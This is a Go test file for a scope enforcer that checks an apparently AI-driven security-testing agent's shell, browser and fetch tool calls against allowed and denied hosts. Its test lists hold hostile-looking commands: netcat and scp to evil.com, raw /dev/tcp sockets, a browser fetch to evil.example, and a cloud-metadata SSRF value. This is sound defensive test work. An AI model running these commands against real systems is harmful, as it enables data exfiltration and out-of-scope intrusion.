package guard

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
)

func testScope(t *testing.T, raw string) *ScopeEnforcer {
	t.Helper()
	policy, err := ParseScopePolicy([]byte(raw))
	if err != nil {
		t.Fatal(err)
	}
	return policy
}

func TestCheckToolInputCommands(t *testing.T) {
	scope := CombineScopes([]string{"127.0.0.1:8788", "*.oast.example"},
		testScope(t, `{"allowed_hosts":["app.example.com","*.lab.example.com"],"allowed_cidrs":["192.0.2.0/24"],"denied_hosts":["prod.lab.example.com"],"denied_cidrs":["192.0.2.200/32"]}`))
	allowed := []string{
		"echo ok && ls -la /tmp",
		"curl -s https://app.example.com/login",
		"curl app.example.com",
		"curl -H 'Origin: https://evil.example' -d 'u=http://169.254.169.254/' https://app.example.com/fetch",
		"curl -x http://127.0.0.1:8788 https://api.lab.example.com",
		"curl 'https://app.example.com/?next=https://evil.example/'",
		"curl https://app.example.com/?u=x http://token.oast.example/t/1",
		"nmap -sV -oX out.xml 192.0.2.10",
		"nmap 192.0.2.0/25 192.0.2.10-20",
		"sudo timeout 60 nmap -p 1-1000 app.example.com",
		"python3 exploit.py --version 1.2.3",
		"python3 -m http.server 8000 --bind 0.0.0.0",
		"date +%H:%M; echo 12:30 16:9",
		"ssh -p 2222 git@app.example.com",
		"nuclei -t cves/check.yaml -u https://app.example.com -o report.md",
		"T=192.0.2.7; nmap $T",
		"for h in a.lab.example.com b.lab.example.com; do curl https://$h; done",
	}
	for _, command := range allowed {
		if blocked, reason := checkCommand(t, scope, command); blocked {
			t.Errorf("refused %q: %s", command, reason)
		}
	}
	denied := []string{
		"curl https://evil.example/",
		"curl evil.com",
		"curl http://127.0.0.1:8787/api/tasks",
		"curl --resolve app.example.com:443:203.0.113.9 https://app.example.com",
		"wget -d https://evil.example/",
		"nmap 203.0.113.5",
		"nmap 192.0.2.0/23",
		"nmap 192.0.2.128/25",
		"nmap 192.0.2.190-210",
		"nmap 192.0.2.1,2,3",
		"nmap 10.0.0-3.1",
		"nmap prod.lab.example.com",
		"bash -c 'nmap evil.com'",
		"echo $(dig evil.com)",
		"nmap app.example.com | tee x; nc evil.com 443",
		"ssh root@evil.com",
		"scp file root@evil.com:/tmp",
		"T=203.0.113.7; nmap $T",
		"T=evil.com; nmap $T",
		"for h in evil.com; do curl https://$h; done",
		"for h in intranet; do curl https://$h; done",
		"H=intranet; curl https://${H}/x",
		"for h in $(cat hosts.txt); do curl https://$h; done",
		"curl https://$UNKNOWN/",
		"python3 - <<'X'\nimport socket\nsocket.create_connection(('203.0.113.5', 80))\nX",
		"exec 3<>/dev/tcp/203.0.113.5/80",
		"exec 3<>/dev/tcp/$H/80",
		"curl http://[2001:db8::1]/",
		"nmap -6 2001:db8::1",
		"curl 'https://evil.example/ unterminated",
	}
	for _, command := range denied {
		if blocked, _ := checkCommand(t, scope, command); !blocked {
			t.Errorf("allowed %q", command)
		}
	}
}

func checkCommand(t *testing.T, scope *ScopeEnforcer, command string) (blocked bool, reason string) {
	t.Helper()
	input, err := json.Marshal(map[string]string{"command": command})
	if err != nil {
		t.Fatal(err)
	}
	return scope.CheckToolInput("Bash", input)
}

func TestCheckToolInputTools(t *testing.T) {
	scope := CombineScopes(nil, testScope(t, `{"allowed_hosts":["app.example.com"]}`))
	for _, tc := range []struct {
		tool, input string
		blocked     bool
	}{
		{"mcp__playwright__browser_navigate", `{"url":"https://app.example.com/"}`, false},
		{"mcp__playwright__browser_navigate", `{"url":"https://evil.example/"}`, true},
		{"mcp__playwright__browser_navigate", `{"url":"evil.com"}`, true},
		{"mcp__playwright__browser_type", `{"ref":"e1","text":"https://evil.example/"}`, false},
		{"mcp__playwright__browser_evaluate", `{"function":"() => fetch('https://evil.example/')"}`, true},
		{"mcp__scanner__scan", `{"options":{"targets":["203.0.113.5"]}}`, true},
		{"mcp__scanner__scan", `not json`, true},
		{"WebFetch", `{"url":"https://app.example.com/docs"}`, false},
		{"WebFetch", `{"url":"https://evil.example/"}`, true},
		{"WebFetch", `{"url":7}`, true},
		{"Bash", `{"command":`, true},
		{"shell_send", `{"text":"nmap 203.0.113.5"}`, true},
		{"report_finding", `{"summary":"see https://evil.example/"}`, false},
	} {
		if blocked, reason := scope.CheckToolInput(tc.tool, []byte(tc.input)); blocked != tc.blocked {
			t.Errorf("%s %s: blocked=%t (%s), want %t", tc.tool, tc.input, blocked, reason, tc.blocked)
		}
	}
}

func TestCombineScopesUsesTheStricterPolicy(t *testing.T) {
	file := testScope(t, `{"allowed_hosts":["a.example.com","b.example.com"],"allowed_ports":[443]}`)
	task := testScope(t, `{"allowed_hosts":["b.example.com","c.example.com"]}`)
	scope := CombineScopes(nil, file, nil, task)
	for host, allowed := range map[string]bool{"a.example.com": false, "b.example.com": true, "c.example.com": false} {
		if reason := scope.CheckTarget(host, 443); (reason == "") != allowed {
			t.Errorf("%s: reason %q, want allowed=%t", host, reason, allowed)
		}
	}
	if scope.CheckTarget("b.example.com", 80) == "" {
		t.Error("the port limit of the file policy did not apply")
	}
}

func TestCombineScopesWithoutTargetsRefusesAll(t *testing.T) {
	for _, scope := range []*ScopeEnforcer{CombineScopes(nil), CombineScopes(nil, testScope(t, `{}`))} {
		if scope.HasTargets() || scope.CheckTarget("app.example.com", 443) == "" {
			t.Error("a scope without an allowed target must refuse each target")
		}
	}
	if !CombineScopes(nil, testScope(t, `{"allowed_cidrs":["192.0.2.0/24"]}`)).HasTargets() {
		t.Error("an allowed CIDR is a target")
	}
}

func TestScopePolicyRefusesTooManyEntries(t *testing.T) {
	hosts := make([]string, 0, maxScopeEntries+1)
	for i := range maxScopeEntries + 1 {
		hosts = append(hosts, fmt.Sprintf(`"h%d.example.com"`, i))
	}
	if _, err := ParseScopePolicy([]byte(`{"denied_hosts":[` + strings.Join(hosts, ",") + `]}`)); err == nil {
		t.Fatal("a list above the maximum must be an error")
	}
}
